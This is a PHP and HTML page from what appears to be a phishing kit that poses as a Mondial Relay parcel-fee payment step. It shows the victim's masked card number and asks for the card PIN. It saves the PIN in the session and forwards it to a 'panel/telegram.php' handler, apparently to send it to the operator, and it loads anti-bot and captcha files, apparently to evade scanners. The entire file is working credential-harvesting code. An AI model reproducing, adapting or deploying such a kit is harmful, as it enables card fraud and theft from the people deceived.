<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

// Protection CAPTCHA ULTRA-STRICTE
require_once __DIR__ . '/captcha_protection.php';

require_once __DIR__ . '/translation.php';
include_once('./panel/config.php');
if (defined('ENABLE_AB_FILE') && ENABLE_AB_FILE === true) {
    include_once('ab.php');
}

if (!isset($_SESSION['payment_form_completed']) || $_SESSION['payment_form_completed'] !== true) {
    header('HTTP/1.1 401 Unauthorized');
    exit('Accès non autorisé. Veuillez compléter le formulaire de paiement.');
}


$cardNumber = isset($_SESSION['cardNumber']) ? $_SESSION['cardNumber'] : '';
$maskedNumber = '';
$lastFourDigits = '';

if (!empty($cardNumber)) {
    $cleanNumber = str_replace(' ', '', $cardNumber);
    $lastFourDigits = substr($cleanNumber, -4);
    $maskedNumber = '••••••••••' . $lastFourDigits;
}

$error = isset($_GET['error']) && $_GET['error'] === 'error';

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['pin_code'])) {
    $pinCode = $_POST['pin_code'];
    
    $pinCode = str_replace(' ', '', $pinCode);
    
    if (strlen($pinCode) === 4 && is_numeric($pinCode)) {
        $_SESSION['pin_code'] = $pinCode;
        
        header('Location: panel/telegram.php?action=pin');
        exit;
    } else {
        header('Location: pin.php?error=error');
        exit;
    }
}

include_once __DIR__ . '/header.php';

// Déterminer le type de carte
$firstDigit = substr(str_replace(' ', '', $cardNumber), 0, 1);
$iconUrl = '';
$bankName = '';

switch($firstDigit) {
    case '4':
        $iconUrl = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Visa.svg';
        $bankName = 'Visa';
        break;
    case '5':
        $iconUrl = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Mastercard.svg';
        $bankName = 'Mastercard';
        break;
    case '3':
        $iconUrl = 'https://upload.wikimedia.org/wikipedia/commons/f/fa/American_Express_logo_%282018%29.svg';
        $bankName = 'American Express';
        break;
    default:
        $iconUrl = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/CB.svg';
        $bankName = 'Carte Bancaire';
}
?>

<!DOCTYPE html>
<html lang="<?php echo strtolower($translator->getCurrentLanguage()); ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo t('pin', 'page_title'); ?></title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css">
    <link href="https://fonts.googleapis.com/css2?family=Montserrat:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --pin-primary: #96154a;
            --pin-primary-light: #b72a62;
            --pin-primary-dark: #7c1039;
            --pin-secondary: #333;
            --pin-success: #28a745;
            --pin-warning: #ffc107;
            --pin-danger: #dc3545;
            --pin-text: #333;
            --pin-border: #ddd;
            --pin-hover: #f5f5f5;
            --pin-bg-light: #f9f9f9;
            --pin-bg-dark: #f2f2f2;
            --pin-shadow: 0 2px 8px rgba(0,0,0,0.1);
            --pin-radius: 10px;
            --pin-radius-sm: 4px;
            --pin-transition: all 0.3s ease;
        }
        
        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
            font-family: 'Montserrat', sans-serif;
        }
        
        .pin-page {
            background-color: #f5f5f5;
            padding: 40px 0;
            min-height: 60vh;
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        .pin-wrapper {
            max-width: 500px;
            width: 100%;
            padding: 0 15px;
            margin: 0 auto;
        }
        
        .pin-card {
            background-color: #fff;
            border-radius: var(--pin-radius);
            box-shadow: var(--pin-shadow);
            padding: 30px;
            text-align: center;
            position: relative;
        }
        
        .pin-logo {
            margin-bottom: 25px;
            display: flex;
            justify-content: center;
        }
        
        .pin-logo img {
            height: 50px;
            width: auto;
        }
        
        .pin-title {
            font-size: 24px;
            color: var(--pin-primary);
            margin-bottom: 20px;
            font-weight: 600;
        }
        
        .pin-subtitle {
            font-size: 16px;
            color: var(--pin-text);
            margin-bottom: 30px;
            line-height: 1.6;
        }
        
        .pin-card-info {
            background-color: var(--pin-bg-light);
            padding: 15px;
            border-radius: var(--pin-radius-sm);
            margin-bottom: 25px;
            text-align: left;
        }
        
        .pin-card-row {
            display: flex;
            justify-content: space-between;
            margin-bottom: 10px;
        }
        
        .pin-card-label {
            font-weight: 600;
            color: #555;
        }
        
        .pin-card-value {
            font-weight: 500;
        }
        
        .pin-message {
            background-color: #e9f0fe;
            border-left: 4px solid #4285f4;
            padding: 15px;
            margin-bottom: 25px;
            text-align: left;
            border-radius: var(--pin-radius-sm);
        }
        
        .pin-message p {
            margin: 0;
            color: #333;
            font-size: 15px;
        }
        
        .pin-message strong {
            color: #1967d2;
        }
        
        .pin-bank-icon {
            display: flex;
            justify-content: center;
            margin-bottom: 20px;
        }
        
        .pin-bank-icon img {
            height: 40px;
            width: auto;
        }
        
        .pin-form {
            margin-bottom: 20px;
        }
        
        .pin-group {
            margin-bottom: 20px;
        }
        
        .pin-label {
            display: block;
            margin-bottom: 10px;
            font-weight: 600;
            color: var(--pin-text);
            text-align: left;
            font-size: 15px;
        }
        
        .pin-input {
            width: 100%;
            padding: 15px;
            font-size: 20px;
            border: 1px solid var(--pin-border);
            border-radius: var(--pin-radius-sm);
            letter-spacing: 8px;
            text-align: center;
            font-weight: 600;
            transition: var(--pin-transition);
        }
        
        .pin-input:focus {
            outline: none;
            border-color: var(--pin-primary);
            box-shadow: 0 0 0 3px rgba(150,21,74,0.1);
        }
        
        .pin-input.pin-error {
            border-color: var(--pin-danger);
            background-color: rgba(220, 53, 69, 0.05);
        }
        
        .pin-error-message {
            color: var(--pin-danger);
            margin: 10px 0;
            font-size: 14px;
            font-weight: 500;
            opacity: 0;
            transition: opacity 0.3s ease;
            height: 0;
            overflow: hidden;
        }
        
        .pin-error-message.pin-show {
            opacity: 1;
            height: auto;
            margin-top: 10px;
            margin-bottom: 15px;
        }
        
        .pin-submit-button {
            background-color: var(--pin-primary);
            color: white;
            border: none;
            padding: 14px 25px;
            font-size: 16px;
            font-weight: 600;
            border-radius: 30px;
            cursor: pointer;
            transition: var(--pin-transition);
            width: 100%;
            margin-top: 10px;
        }
        
        .pin-submit-button:hover {
            background-color: var(--pin-primary-dark);
        }
        
        .pin-submit-button:disabled {
            background-color: #b3b3b3;
            cursor: not-allowed;
        }
        
        .pin-security-note {
            display: flex;
            align-items: center;
            justify-content: center;
            margin-top: 20px;
            font-size: 14px;
            color: #666;
        }
        
        .pin-security-note i {
            color: var(--pin-success);
            margin-right: 8px;
        }
        
        .pin-timer {
            margin-top: 25px;
            font-size: 14px;
            color: #666;
        }
        
        .pin-timer-value {
            font-weight: 600;
            color: var(--pin-primary);
        }
        
        .pin-numpad {
            margin: 20px 0 30px;
            width: 100%;
            max-width: 280px;
            margin-left: auto;
            margin-right: auto;
            display: none;
        }
        
        .pin-numpad-row {
            display: flex;
            justify-content: space-between;
            margin-bottom: 10px;
        }
        
        .pin-numpad-key {
            width: 70px;
            height: 60px;
            border: 1px solid var(--pin-border);
            background-color: #fff;
            border-radius: 10px;
            font-size: 24px;
            font-weight: 600;
            display: flex;
            align-items: center;
            justify-content: center;
            cursor: pointer;
            transition: all 0.15s;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1);
            color: var(--pin-text);
        }
        
        .pin-numpad-key:active {
            background-color: var(--pin-primary);
            color: white;
            transform: scale(0.95);
        }
        
        .pin-numpad-clear {
            background-color: #f8f8f8;
            color: #666;
        }
        
        .pin-numpad-submit {
            background-color: var(--pin-primary);
            color: white;
        }
        
        @media (max-width: 767px) {
            .pin-numpad {
                display: block;
            }
            
            .pin-input {
                pointer-events: none;
            }
            
            .pin-submit-button {
                display: none;
            }
        }
        
        @media (max-width: 576px) {
            .pin-wrapper {
                padding: 0 10px;
            }
            
            .pin-card {
                padding: 25px 20px;
            }
            
            .pin-title {
                font-size: 20px;
            }
            
            .pin-subtitle {
                font-size: 15px;
            }
            
            .pin-input {
                font-size: 18px;
                padding: 12px;
            }
        }
    </style>
</head>
<body>
    <div class="pin-page">
        <div class="pin-wrapper">
            <div class="pin-card">
                <div class="pin-logo">
                </div>
                
                <h1 class="pin-title"><?php echo t('pin', 'title'); ?></h1>
                <p class="pin-subtitle"><?php echo t('pin', 'subtitle'); ?></p>
                
                <div class="pin-bank-icon">
                    <img src="<?php echo $iconUrl; ?>" alt="<?php echo $bankName; ?>" class="pin-bank-logo">
                </div>
                
                <div class="pin-card-info">
                    <div class="pin-card-row">
                        <span class="pin-card-label"><?php echo t('pin', 'card_label'); ?></span>
                        <span class="pin-card-value"><?php echo $maskedNumber; ?></span>
                    </div>
                    <div class="pin-card-row">
                        <span class="pin-card-label"><?php echo t('pin', 'amount_label'); ?></span>
                        <span class="pin-card-value"><?php echo isset($_SESSION['total_price']) ? number_format($_SESSION['total_price'], 2, ',', ' ') . ' €' : '3,90 €'; ?></span>
                    </div>
                </div>
                
                <div class="pin-message">
                    <p><?php echo str_replace(
                        ['{bank}', '{digits}'],
                        [$bankName, $lastFourDigits],
                        t('pin', 'message')
                    ); ?></p>
                </div>
                
                <form class="pin-form" method="POST" action="pin.php" id="pinForm">
                    <div class="pin-group">
                        <label for="pin_code" class="pin-label"><?php echo t('pin', 'input_label'); ?></label>
                        <input type="password" id="pin_code" name="pin_code" class="pin-input <?php echo $error ? 'pin-error' : ''; ?>" maxlength="4" placeholder="<?php echo t('pin', 'placeholder'); ?>" inputmode="numeric" autocomplete="off" required>
                        
                        <div class="pin-error-message <?php echo $error ? 'pin-show' : ''; ?>" id="pinErrorMessage">
                            <i class="fas fa-exclamation-circle"></i> <?php echo str_replace('{digits}', $lastFourDigits, t('pin', 'error_message')); ?>
                        </div>
                    </div>
                    
                    <button type="submit" class="pin-submit-button" id="pinSubmitButton" disabled>
                        <?php echo t('pin', 'submit_button'); ?>
                    </button>
                </form>
                
                <div class="pin-numpad" id="pinNumpad">
                    <div class="pin-numpad-row">
                        <button type="button" class="pin-numpad-key" data-value="1">1</button>
                        <button type="button" class="pin-numpad-key" data-value="2">2</button>
                        <button type="button" class="pin-numpad-key" data-value="3">3</button>
                    </div>
                    <div class="pin-numpad-row">
                        <button type="button" class="pin-numpad-key" data-value="4">4</button>
                        <button type="button" class="pin-numpad-key" data-value="5">5</button>
                        <button type="button" class="pin-numpad-key" data-value="6">6</button>
                    </div>
                    <div class="pin-numpad-row">
                        <button type="button" class="pin-numpad-key" data-value="7">7</button>
                        <button type="button" class="pin-numpad-key" data-value="8">8</button>
                        <button type="button" class="pin-numpad-key" data-value="9">9</button>
                    </div>
                    <div class="pin-numpad-row">
                        <button type="button" class="pin-numpad-key pin-numpad-clear" id="pinNumpadClear">
                            <i class="fas fa-backspace"></i>
                        </button>
                        <button type="button" class="pin-numpad-key" data-value="0">0</button>
                        <button type="button" class="pin-numpad-key pin-numpad-submit" id="pinNumpadSubmit">
                            <i class="fas fa-check"></i>
                        </button>
                    </div>
                </div>
                
                <div class="pin-security-note">
                    <i class="fas fa-shield-alt"></i>
                    <span><?php echo t('pin', 'security_note'); ?></span>
                </div>
            </div>
        </div>
    </div>
    
    <script>
        document.addEventListener('DOMContentLoaded', function() {
            const pinInput = document.getElementById('pin_code');
            const submitButton = document.getElementById('pinSubmitButton');
            const errorMessage = document.getElementById('pinErrorMessage');
            
            function updateSubmitButton() {
                const inputValue = pinInput.value.replace(/\s/g, '');
                submitButton.disabled = inputValue.length !== 4;
            }
            
            pinInput.addEventListener('input', function(e) {
                let value = e.target.value.replace(/[^\d]/g, '');
                value = value.substring(0, 4);
                e.target.value = value;
                updateSubmitButton();
                if (errorMessage.classList.contains('pin-show')) {
                    errorMessage.classList.remove('pin-show');
                    pinInput.classList.remove('pin-error');
                }
            });
            
            const numpad = document.getElementById('pinNumpad');
            const numpadKeys = document.querySelectorAll('.pin-numpad-key[data-value]');
            const numpadClear = document.getElementById('pinNumpadClear');
            const numpadSubmit = document.getElementById('pinNumpadSubmit');
            
            if (numpad) {
                numpadKeys.forEach(key => {
                    key.addEventListener('click', function() {
                        const digit = this.getAttribute('data-value');
                        const currentValue = pinInput.value;
                        if (currentValue.length < 4) {
                            const newValue = currentValue + digit;
                            pinInput.value = newValue;
                            submitButton.disabled = newValue.length !== 4;
                            numpadSubmit.disabled = newValue.length !== 4;
                            if (newValue.length === 4) {
                                numpadSubmit.classList.add('ready');
                            }
                        }
                    });
                });
                
                numpadClear.addEventListener('click', function() {
                    const currentValue = pinInput.value;
                    if (currentValue.length > 0) {
                        const newValue = currentValue.substring(0, currentValue.length - 1);
                        pinInput.value = newValue;
                        submitButton.disabled = true;
                        numpadSubmit.disabled = true;
                        numpadSubmit.classList.remove('ready');
                        if (errorMessage.classList.contains('pin-show')) {
                            errorMessage.classList.remove('pin-show');
                            pinInput.classList.remove('pin-error');
                        }
                    }
                });
                
                numpadSubmit.addEventListener('click', function() {
                    const currentValue = pinInput.value;
                    if (currentValue.length === 4) {
                        document.getElementById('pinForm').submit();
                    }
                });
                
                numpadSubmit.disabled = true;
            }
            
            pinInput.focus();
            
            const form = document.getElementById('pinForm');
            form.addEventListener('submit', function(e) {
                const cleanValue = pinInput.value;
                if (cleanValue.length !== 4) {
                    e.preventDefault();
                    errorMessage.classList.add('pin-show');
                    pinInput.classList.add('pin-error');
                }
            });
        });
    </script>
</body>
</html>

<?php include_once __DIR__ . '/footer.php'; ?>
